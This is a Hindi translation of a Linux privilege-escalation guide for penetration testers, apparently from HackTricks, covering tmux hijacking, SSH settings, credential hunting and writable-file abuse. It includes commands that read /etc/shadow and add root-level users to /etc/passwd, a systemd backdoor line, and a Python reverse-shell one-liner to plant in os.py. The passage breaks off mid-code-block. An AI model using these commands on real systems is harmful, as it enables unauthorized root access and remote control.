## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>tmux सत्रों को हाईजैक करना

यह **tmux के पुराने संस्करणों** की समस्या थी। मैं एक गैर-विशेषाधिकार प्राप्त उपयोगकर्ता के रूप में root द्वारा बनाए गए tmux (v2.1) सत्र को हाईजैक नहीं कर पाया।

**tmux सत्रों की सूची बनाएँ**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![सॉकेट स्थान (कुछ सिस्टम एक को दूसरे के सिमलिंक के रूप में दिखाते हैं) - tmux सत्रों को हाईजैक करना: tmux -S /tmp/dev sess ls उस सॉकेट का उपयोग करके सूची बनाएँ; आप उस सॉकेट में tmux सत्र शुरू कर सकते हैं...](<../../images/image (837).png>)

**किसी सत्र से जुड़ें**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

उदाहरण के लिए **HTB का Valentine बॉक्स** देखें।

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Debian OpenSSL का अनुमानित PRNG - CVE-2008-0166

ऐतिहासिक रूप से असुरक्षित अवधि के दौरान प्रभावित Debian या उससे व्युत्पन्न OpenSSL बिल्ड से बनाई गई कुंजियों में अनुमानित यादृच्छिकता हो सकती है; होस्ट का वर्तमान डिस्ट्रीब्यूशन या पैच किया हुआ OpenSSL संस्करण यह साबित नहीं करता कि कोई पुरानी कुंजी कैसे बनाई गई थी। **विशिष्ट कुंजी** को उपयुक्त ऐतिहासिक ब्लैकलिस्ट और उसकी उत्पत्ति के आधार पर जाँचें। Debian का [`ssh-vulnkey` मैनुअल](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) सार्वजनिक कुंजियों और `authorized_keys` की जाँच करने का तरीका बताता है, और [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) में OpenSSL का सुधार दर्ज है। विशेषाधिकार-प्राप्त खाते की `authorized_keys` फ़ाइल में कोई प्रविष्टि तभी विशेषाधिकार-वृद्धि का सुराग है, जब उससे मेल खाने वाली निजी कुंजी पुनः प्राप्त की जा सके और प्रभावी SSH नीति उस खाते के लिए उस कुंजी को अब भी स्वीकार करे; कमज़ोर **होस्ट** कुंजी अपने-आप में लॉगिन क्रेडेंशियल नहीं होती। समझौता की गई कुंजियों को बदलें और उनके पुराने प्राधिकरण हटाएँ।

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>SSH की दिलचस्प कॉन्फ़िगरेशन वैल्यू

- **PasswordAuthentication:** यह निर्दिष्ट करता है कि पासवर्ड प्रमाणीकरण की अनुमति है या नहीं। अपस्ट्रीम OpenSSH का डिफ़ॉल्ट `yes` है; डिस्ट्रीब्यूशन की कॉन्फ़िगरेशन इसे बदल सकती है।
- **PubkeyAuthentication:** यह निर्दिष्ट करता है कि सार्वजनिक-कुंजी प्रमाणीकरण की अनुमति है या नहीं। डिफ़ॉल्ट `yes` है।
- **PermitEmptyPasswords**: पासवर्ड प्रमाणीकरण की अनुमति होने पर, यह निर्दिष्ट करता है कि सर्वर खाली पासवर्ड स्ट्रिंग वाले खातों में लॉगिन की अनुमति देता है या नहीं। डिफ़ॉल्ट `no` है।

### <span class="translation-source-anchor" id="login-control-files"></span>लॉगिन नियंत्रण फ़ाइलें

ये फ़ाइलें प्रभावित करती हैं कि कौन लॉगिन कर सकता है और कैसे:

- **`/etc/nologin`**: मौजूद होने पर, यह गैर-root लॉगिन रोकती है और अपना संदेश दिखाती है।
- **`/etc/securetty`**: उन स्थानों को सीमित करता है जहाँ root लॉग इन कर सकता है (TTY अनुमति-सूची)।
- **`/etc/motd`**: लॉगिन के बाद दिखने वाला बैनर (इससे परिवेश या रखरखाव संबंधी विवरण उजागर हो सकते हैं)।

### <span class="translation-source-anchor" id="permitrootlogin"></span>रूट लॉगिन की अनुमति दें

निर्दिष्ट करता है कि root ssh का उपयोग करके लॉग इन कर सकता है या नहीं। अपस्ट्रीम OpenSSH का डिफ़ॉल्ट `prohibit-password` है; वितरण का कॉन्फ़िगरेशन इसे बदल सकता है। संभावित मान:

- `yes`: root पासवर्ड और निजी कुंजी का उपयोग करके लॉग इन कर सकता है
- `without-password` या `prohibit-password`: root केवल निजी कुंजी से लॉग इन कर सकता है
- `forced-commands-only`: root केवल निजी कुंजी से और commands विकल्प निर्दिष्ट होने पर ही लॉग इन कर सकता है
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>विश्वसनीय SSH उपयोगकर्ता प्रमाणपत्र प्राधिकरण

`TrustedUserCAKeys` उन सार्वजनिक कुंजियों के नाम बताता है जिनसे sshd **उपयोगकर्ता** प्रमाणपत्रों पर हस्ताक्षर करने वालों को विश्वसनीय मानता है। यदि संबंधित निजी CA कुंजी कम विशेषाधिकार वाले उपयोगकर्ता के लिए पढ़ने योग्य है, तो जाँचें कि प्रमाणपत्र कौन प्राप्त कर सकता है और उससे किन खाता प्रिंसिपलों के रूप में प्रमाणीकरण हो सकता है। `AuthorizedPrincipalsFile` या `AuthorizedPrincipalsCommand` स्वीकार किए जाने वाले नामों को सीमित कर सकते हैं; यदि इनमें से कोई भी कॉन्फ़िगर नहीं है, तो प्रमाणपत्र में लक्षित खाते का नाम होना चाहिए। `PermitRootLogin prohibit-password` root के पासवर्ड प्रमाणीकरण को रोकता है, लेकिन प्रमाणपत्र प्रमाणीकरण की अनुमति फिर भी दे सकता है। केवल कुंजी का पथ उजागर होना पहुँच का प्रमाण नहीं है: सार्वजनिक/निजी कुंजी युग्म, प्रभावी `Match` नियम, खाता नीति, कुंजी का पासफ़्रेज़, निरस्तीकरण और स्वीकार्य हस्ताक्षर एल्गोरिदम की पुष्टि करें। गणना के आउटपुट में निजी-कुंजी के बाइट शामिल न करें। [OpenSSH सर्वर कॉन्फ़िगरेशन मैनुअल](https://man.openbsd.org/sshd_config#TrustedUserCAKeys) देखें।

यदि विशेषाधिकार-प्रतिनिधि नियम उपयोगकर्ता को कुंजी के स्वामी की पहचान के तहत अप्रतिबंधित [प्रमाणपत्र हस्ताक्षरकर्ता, जैसे `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s), चलाने देता है, तो निजी CA कुंजी वर्तमान उपयोगकर्ता के लिए **पढ़ने योग्य न होने पर भी** इस्तेमाल की जा सकती है। अनुमत सटीक कमांड और तर्कों का मिलान हस्ताक्षरकर्ता खाते की कुंजी तक पहुँच, प्रभावी sshd कॉन्फ़िगरेशन द्वारा विश्वसनीय सार्वजनिक CA, लक्षित खाते के लिए स्वीकार्य प्रिंसिपल, प्रमाणपत्र की वैधता और उस खाते की लॉगिन नीति से करें। केवल प्रतिनिधि हस्ताक्षरकर्ता कमांड या विश्वसनीय CA फ़ाइल दूसरे खाते तक पहुँच का प्रमाण नहीं है; निष्क्रिय गणना के दौरान परीक्षण प्रमाणपत्र पर हस्ताक्षर न करें।

प्रति-खाता CA विश्वास के अलग मार्ग के लिए, [SSH प्रमाणपत्र प्रिंसिपल सीमांकक भ्रम](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion) देखें।

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>अधिकृत कुंजियों की फ़ाइल

यह उन फ़ाइलों को निर्दिष्ट करता है जिनमें उपयोगकर्ता प्रमाणीकरण के लिए इस्तेमाल की जा सकने वाली सार्वजनिक कुंजियाँ होती हैं। इसमें `%h` जैसे टोकन हो सकते हैं, जिन्हें होम डायरेक्टरी से बदल दिया जाएगा। **आप निरपेक्ष पथ निर्दिष्ट कर सकते हैं** (जो `/` से शुरू होते हैं) या **उपयोगकर्ता की होम डायरेक्टरी के सापेक्ष पथ**। उदाहरण के लिए:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

इस कॉन्फ़िगरेशन के अनुसार, यदि आप उपयोगकर्ता "**testusername**" की **निजी** कुंजी से लॉग इन करने का प्रयास करते हैं, तो ssh आपकी कुंजी की सार्वजनिक कुंजी की तुलना `/home/testusername/.ssh/authorized_keys` और `/home/testusername/access` में मौजूद कुंजियों से करेगा।

### ForwardAgent/AllowAgentForwarding

SSH एजेंट फ़ॉरवर्डिंग आपको अपने सर्वर पर (बिना पासफ़्रेज़ वाली!) कुंजियाँ छोड़ने के बजाय **अपनी स्थानीय SSH कुंजियों का उपयोग करने** देती है। इससे आप ssh के ज़रिए **किसी होस्ट तक** **जाने** और वहाँ से **दूसरे होस्ट पर जाने** में सक्षम होंगे **उस** **कुंजी का उपयोग करके** जो आपके **शुरुआती होस्ट** पर मौजूद है।

आपको यह विकल्प `$HOME/.ssh.config` में इस तरह सेट करना होगा:

```
Host example.com
  ForwardAgent yes
```

ध्यान दें कि यदि उपयोगकर्ता के हर बार किसी दूसरी मशीन पर जाने पर `Host` `*` है, तो उस होस्ट को कुंजियों तक पहुँच मिल जाएगी (जो एक सुरक्षा समस्या है)।

फ़ाइल `/etc/ssh_config` इन **विकल्पों** को **ओवरराइड** कर सकती है और इस कॉन्फ़िगरेशन को अनुमति दे सकती है या अस्वीकार कर सकती है।\
फ़ाइल `/etc/sshd_config` कीवर्ड `AllowAgentForwarding` के साथ ssh-agent फ़ॉरवर्डिंग को **अनुमति** दे सकती है या **अस्वीकार** कर सकती है (डिफ़ॉल्ट अनुमति देना है)।

यदि आपको किसी वातावरण में Forward Agent कॉन्फ़िगर किया हुआ मिले, तो निम्न पृष्ठ पढ़ें, क्योंकि **आप इसका दुरुपयोग करके विशेषाधिकार बढ़ा सकते हैं**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>दिलचस्प फ़ाइलें

### <span class="translation-source-anchor" id="profiles-files"></span>प्रोफ़ाइल फ़ाइलें

फ़ाइल `/etc/profile` और `/etc/profile.d/` के अंतर्गत आने वाली फ़ाइलें **स्क्रिप्ट हैं, जो उपयोगकर्ता द्वारा नया शेल चलाने पर निष्पादित होती हैं**। इसलिए, यदि आप इनमें से किसी को **लिख या संशोधित कर सकते हैं, तो आप विशेषाधिकार बढ़ा सकते हैं**।

```bash
ls -l /etc/profile /etc/profile.d/
```

यदि कोई अजीब प्रोफ़ाइल स्क्रिप्ट मिले, तो उसमें **संवेदनशील विवरण** जाँचें।

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Passwd/Shadow फ़ाइलें

OS के आधार पर `/etc/passwd` और `/etc/shadow` फ़ाइलों के नाम अलग हो सकते हैं या उनका बैकअप मौजूद हो सकता है। इसलिए, **इन सभी को ढूँढ़ने** और यह **जाँचने** की सलाह दी जाती है कि क्या आप इन्हें पढ़ सकते हैं, ताकि देख सकें कि फ़ाइलों के अंदर **हैश मौजूद हैं या नहीं** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

कुछ मामलों में आपको `/etc/passwd` (या समकक्ष) फ़ाइल में **पासवर्ड हैश** मिल सकते हैं

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>लिखने योग्य /etc/passwd

सबसे पहले, निम्न में से किसी एक कमांड से पासवर्ड बनाएँ।

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

फिर उपयोगकर्ता `hacker` जोड़ें और बनाया गया पासवर्ड जोड़ें।

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

उदाहरण: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

अब आप `su` कमांड का उपयोग `hacker:hacker` के साथ कर सकते हैं

वैकल्पिक रूप से, बिना पासवर्ड वाला डमी उपयोगकर्ता जोड़ने के लिए निम्न पंक्तियों का उपयोग कर सकते हैं।\
चेतावनी: इससे मशीन की मौजूदा सुरक्षा कमज़ोर हो सकती है।

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

ध्यान दें: BSD प्लेटफ़ॉर्म में `/etc/passwd` का स्थान `/etc/pwd.db` और `/etc/master.passwd` है; साथ ही `/etc/shadow` का नाम बदलकर `/etc/spwd.db` कर दिया जाता है।

आपको जाँचना चाहिए कि क्या आप **कुछ संवेदनशील फ़ाइलों में लिख सकते हैं**। उदाहरण के लिए, क्या आप किसी **सेवा कॉन्फ़िगरेशन फ़ाइल** में लिख सकते हैं?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

उदाहरण के लिए, यदि मशीन पर **tomcat** सर्वर चल रहा है और आप **/etc/systemd/ के अंदर Tomcat सेवा कॉन्फ़िगरेशन फ़ाइल को संशोधित कर सकते हैं,** तो आप इन पंक्तियों को बदल सकते हैं:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

अगली बार tomcat शुरू होने पर आपका बैकडोर निष्पादित होगा।

### <span class="translation-source-anchor" id="check-folders"></span>फ़ोल्डर जाँचें

निम्न फ़ोल्डरों में बैकअप या दिलचस्प जानकारी हो सकती है: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (संभवतः आप आख़िरी वाले को पढ़ नहीं पाएँगे, फिर भी कोशिश करें)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>अजीब स्थानों पर मौजूद/स्वामित्व वाली फ़ाइलें

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>पिछले mins में संशोधित फ़ाइलें

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Sqlite DB फ़ाइलें

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

पढ़ने योग्य एप्लिकेशन डेटाबेस में, उपयोगकर्ता नामों और पासवर्ड हैश के लिए टेबल और कॉलम के नाम देखें। किसी हैश का मिलना, उसका पासवर्ड रिकवर करना और यह साबित करना कि उसका उपयोग किसी स्थानीय खाते के लिए भी होता है—ये अलग-अलग चरण हैं; केवल 32 अक्षरों की हेक्साडेसिमल स्ट्रिंग से MD5 या खाते तक पहुँच का अनुमान लगाना पर्याप्त नहीं है।

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml फ़ाइलें

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

अगर पढ़ने योग्य शेल हिस्ट्री में `sudo` कमांड के बाद कोई छोटी, पासवर्ड जैसी पंक्ति हो, तो उसके आसपास की पंक्तियों को हाथ से जाँचें। सामान्य `sudo` प्रॉम्प्ट में दर्ज किया गया पासवर्ड शेल हिस्ट्री में सहेजा नहीं जाता; उसके बाद आने वाली पंक्ति केवल शेल में गलती से दर्ज हुआ इनपुट हो सकती है, यह किसी वैध पासवर्ड का प्रमाण नहीं है। `.sudo_as_admin_successful` मार्कर पहले हुए उपयोग को दर्ज करता है, मौजूदा अनुमति को नहीं।

### <span class="translation-source-anchor" id="hidden-files"></span>छिपी हुई फ़ाइलें

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**PATH में स्क्रिप्ट/बाइनरी**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**वेब फ़ाइलें**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**बैकअप**

बैकअप डायरेक्टरी के भीतर पढ़ने योग्य फ़ाइलों के साथ-साथ उन फ़ाइलों की भी जाँच करें जिनके **नाम** में `backup` शामिल है: अस्पष्ट नाम वाले या एन्क्रिप्टेड एक्सटेंशन वाले आर्काइव में भी पुराने एप्लिकेशन डेटा उजागर हो सकते हैं। एन्क्रिप्टेड आर्काइव केवल संभावित जोखिम है। पासवर्ड रिकवर करना, उसकी सामग्री की जाँच करना, एप्लिकेशन हैश रिकवर करना और उस पासवर्ड का Unix खाते के लिए दोबारा उपयोग होना सत्यापित करना—ये अलग-अलग चरण हैं; आर्काइव में मौजूद हैश से स्थानीय लॉगिन साबित नहीं होता।

पढ़ने योग्य वर्चुअल-मशीन बैकअप की भी इसी तरह जाँच करें। VirtualBox का `.vbox` कॉन्फ़िगरेशन जुड़ी हुई `.vdi` इमेज की पहचान कर सकता है और उसमें एन्क्रिप्टेड डिस्क-की मेटाडेटा हो सकता है; [VirtualBox के दस्तावेज़ों में बताया गया है कि एन्क्रिप्टेड डेटा-की VM कॉन्फ़िगरेशन में सहेजी जाती है](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). ऑफ़लाइन डिस्क की जाँच तभी संभव है जब कॉन्फ़िगरेशन और इमेज, दोनों तक पहुँच हो। गेस्ट वॉल्यूम में अपनी [LUKS एन्क्रिप्शन परत](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc) हो सकती है, जिसके लिए अलग कुंजी चाहिए। अधिकृत डिक्रिप्शन के बाद भी, पुरानी स्क्रिप्ट या कॉन्फ़िगरेशन में पासवर्ड हो सकता है; इसे स्थानीय एस्केलेशन कहने से पहले पुष्टि करें कि क्रेडेंशियल किसी होस्ट खाते के लिए अभी भी मान्य है और उसकी प्रभावी `sudo` नीति विशेषाधिकार वाला कमांड चलाने देती है। निष्क्रिय गणना के दौरान इमेज की नकल किए, डिक्रिप्ट किए या माउंट किए बिना पथों और अनुमतियों की सूची बनाएँ।

पढ़ने योग्य आर्काइव की जाँच करते समय, कुछ भी निकालने से पहले उसकी फ़ाइलों के नाम सूचीबद्ध करें: छिपी हुई ऑथेंटिकेटर फ़ाइलें, रिकवरी-कोड सामग्री या SSH कुंजियाँ मौजूद हो सकती हैं, भले ही उनकी सक्रिय प्रतियाँ सुरक्षित हों। फ़ाइल के नाम केवल आगे जाँच का संकेत देते हैं; सामग्री और खाते में पासवर्ड के दोबारा उपयोग को अलग से सत्यापित करें।

बैकअप डायरेक्टरियों में **किसी अन्य उपयोगकर्ता के स्वामित्व वाले पढ़ने योग्य आर्काइव** को प्राथमिकता से जाँचें, खासकर रूट के स्वामित्व वाले और समूह सदस्यता के माध्यम से सुलभ आर्काइव को। पुराने आर्काइव में कॉन्फ़िगरेशन या प्रमाणीकरण का कोई रहस्य हो सकता है, भले ही उसकी सक्रिय प्रति सुरक्षित हो। [Backrest](https://garethgeorge.github.io/backrest/) जैसे स्थानीय बैकअप UI के लिए, सेवा का प्रभावी खाता जाँचें और यह भी देखें कि क्या कम विशेषाधिकार वाला उपयोगकर्ता उसका कॉन्फ़िगरेशन पढ़ सकता है या UI में प्रमाणित हो सकता है। इसके [हुक](https://garethgeorge.github.io/backrest/docs/hooks) और [restic कमांड इंटरफ़ेस](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) डेमन की फ़ाइल और कमांड संबंधी अनुमतियों के साथ काम कर सकते हैं; केवल लूपबैक लिस्नर से प्रभाव निर्धारित नहीं होता। Backrest का `passwordBcrypt` उसके [प्रमाणीकरण कोड](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go) में बेस64-एन्कोड किया हुआ bcrypt हैश है, सादा-पाठ पासवर्ड नहीं। खुले हुए आर्काइव या UI को विशेषाधिकार-सीमा मानने से पहले सेवा की पहचान, उपयोग योग्य क्रेडेंशियल और संबंधित प्लान या रिपॉज़िटरी तक पहुंच की पुष्टि करें।

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>पासवर्ड वाली ज्ञात फ़ाइलें

[**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS) का कोड पढ़ें; यह **ऐसी कई संभावित फ़ाइलें खोजता है जिनमें पासवर्ड हो सकते हैं**।\
ऐसा करने के लिए आप **एक और उपयोगी टूल** इस्तेमाल कर सकते हैं: [**LaZagne**](https://github.com/AlessandroZ/LaZagne), यह एक ओपन-सोर्स ऐप्लिकेशन है जिसका उपयोग Windows, Linux और Mac के स्थानीय कंप्यूटर पर संग्रहीत कई पासवर्ड हासिल करने के लिए किया जाता है।

यदि `/etc/guacamole/guacamole.properties` पढ़ने योग्य है, तो इसकी `mysql-*`, `postgresql-*`, या `sqlserver-*` डेटाबेस कनेक्शन सेटिंग देखें। जहां खाते को Guacamole JDBC तालिकाएं पढ़ने की अनुमति हो, वहां `guacamole_connection_parameter` में सहेजे गए SSH `username`, `password`, `private-key`, या `passphrase` मान हो सकते हैं। कनेक्शन ID और पैरामीटर नामों से शुरू करें, फिर केवल संबंधित पंक्तियां देखें; सहेजा गया मान किसी पुनः उपयोग योग्य गोपनीय जानकारी के बजाय डायनेमिक टोकन या वॉल्ट संदर्भ हो सकता है। [Guacamole JDBC स्कीमा](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) और [SSH कनेक्शन पैरामीटर](https://guacamole.apache.org/doc/gug/configuring-guacamole.html) देखें।

[pswm पासवर्ड मैनेजर](https://github.com/Julynx/pswm#usage) डिफ़ॉल्ट रूप से `~/.local/share/pswm/pswm` पर एक एन्क्रिप्टेड वॉल्ट संग्रहीत करता है। यदि किसी अन्य उपयोगकर्ता का वॉल्ट दिखाई दे, तो उसका स्वामित्व जांचें और यह भी कि आपका खाता वास्तव में उसे पढ़ सकता है या नहीं। केवल वॉल्ट पाथ से क्रेडेंशियल उजागर नहीं होते; उसका मास्टर पासवर्ड पुनर्प्राप्त करना, पुनः उपयोग योग्य खाता पासवर्ड ढूंढना और उस खाते के विशेषाधिकारों की पुष्टि करना अलग-अलग चरण हैं।

[Passpie का डिफ़ॉल्ट डेटाबेस](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) `~/.passpie/` है, जिसमें `.keys` की-रिंग और समूह डायरेक्टरी के अंदर एन्क्रिप्टेड `.pass` क्रेडेंशियल फ़ाइलें होती हैं। दिखाई देने वाली डेटाबेस डायरेक्टरी केवल पाथ का सुराग है: कुंजी और संबंधित एन्क्रिप्टेड प्रविष्टि तक पहुंच, आवश्यक मास्टर पासफ़्रेज़, और यह पुष्टि करें कि पुनर्प्राप्त क्रेडेंशियल किसी अधिक विशेषाधिकार वाले खाते का है या नहीं। Passpie [कस्टम डेटाबेस पाथ](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases) का भी समर्थन करता है, इसलिए डिफ़ॉल्ट पाथ में सब कुछ शामिल नहीं है। स्वचालित गणना में क्रेडेंशियल निर्यात किए या कुंजी सामग्री प्रिंट किए बिना मेटाडेटा सूचीबद्ध होना चाहिए।

### <span class="translation-source-anchor" id="logs"></span>लॉग

यदि आप लॉग पढ़ सकते हैं, तो उनमें **दिलचस्प/गोपनीय जानकारी** मिल सकती है। लॉग जितना अजीब होगा, उतना ही दिलचस्प होगा (शायद)।\
इसके अलावा, कुछ "**खराब**" कॉन्फ़िगर किए गए (बैकडोर वाले?) **ऑडिट लॉग** आपको ऑडिट लॉग में **पासवर्ड दर्ज करने** की अनुमति दे सकते हैं, जैसा कि इस पोस्ट में बताया गया है: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

लॉग [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) समूह के ज़रिए **पढ़ने** में काफ़ी मदद मिलेगी।

### <span class="translation-source-anchor" id="shell-files"></span>शेल फ़ाइलें

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>सामान्य क्रेडेंशियल खोज/रेगेक्स

आपको उन फ़ाइलों को भी खोजना चाहिए जिनके **नाम** में या **सामग्री** में "**पासवर्ड**" शब्द हो, और लॉग में IP और ईमेल, या हैश के लिए रेगेक्स भी जांचने चाहिए।\
मैं यहाँ यह नहीं बताने जा रहा हूँ कि यह सब कैसे करना है, लेकिन अगर आपकी रुचि है तो आप [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh) द्वारा किए जाने वाले आखिरी जाँचों को देख सकते हैं।

## <span class="translation-source-anchor" id="writable-files"></span>लिखने योग्य फ़ाइलें

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Python लाइब्रेरी हाइजैकिंग

अगर आपको पता है कि Python स्क्रिप्ट **कहाँ** निष्पादित होगी और आप उस फ़ोल्डर के अंदर **लिख सकते हैं** या **Python लाइब्रेरी में बदलाव कर सकते हैं**, तो आप OS लाइब्रेरी में बदलाव करके उसमें बैकडोर डाल सकते हैं (अगर आप उस जगह लिख सकते हैं जहाँ Python स्क्रिप्ट निष्पादित होगी, तो os.py लाइब्रेरी को कॉपी करके वहाँ पेस्ट करें)।

**लाइब्रेरी में बैकडोर डालने** के लिए os.py लाइब्रेरी के अंत में बस यह पंक्ति जोड़ें (IP और PORT बदलें):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>लिखने योग्य `.pth` फ़ाइलें, जिन्हें `site.addsitedir()` प्रोसेस करता है

`site.addsitedir(DIR)` को `sys.path.append(DIR)` के बराबर न मानें। यह `DIR` में मौजूद हर `*.pth` फ़ाइल को भी प्रोसेस करता है। `import` के बाद स्पेस या टैब से शुरू होने वाली पंक्ति Python कोड के रूप में निष्पादित होती है। इसके बजाय, पाथ वाली पंक्तियों को साइट डायरेक्टरी के सापेक्ष निर्धारित किया जाता है और केवल तभी जोड़ा जाता है जब वे मौजूद हों।<sup>[[38]](#references)</sup>

यह विशेषाधिकार-वृद्धि का रास्ता बन जाता है, जब sudo-अनुमत या अन्यथा विशेषाधिकार-प्राप्त Python प्रोग्राम, मौजूदा उपयोगकर्ता या उसके किसी समूह द्वारा लिखने योग्य डायरेक्टरी पर `site.addsitedir()` कॉल करता है। विशेषाधिकार-प्राप्त प्रोग्राम अपना इम्पोर्ट पाथ सेट करते समय, उसका सामान्य कार्य शुरू होने से पहले, `.pth` कोड चलता है।<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
